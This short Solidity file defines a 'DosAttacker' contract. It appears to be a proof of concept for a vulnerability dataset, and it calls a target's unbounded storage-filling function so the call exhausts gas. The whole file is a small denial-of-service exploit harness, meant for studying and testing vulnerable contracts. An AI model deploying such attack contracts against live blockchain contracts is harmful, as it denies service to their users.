pragma solidity ^0.4.24;

import "../dataset/denial_of_service/dos_simple.sol";

contract DosAttacker {
    DosOneFunc public target;

    constructor(address _t) public {
        target = DosOneFunc(_t);
    }

    // Trigger the unbounded storage-filling loop. On the vulnerable
    // contract this single call consumes an enormous amount of gas
    // (hundreds of storage writes), which is the DoS-by-gas-limit sink.
    function attack() public returns (bool) {
        return target.ifillArray();
    }
}
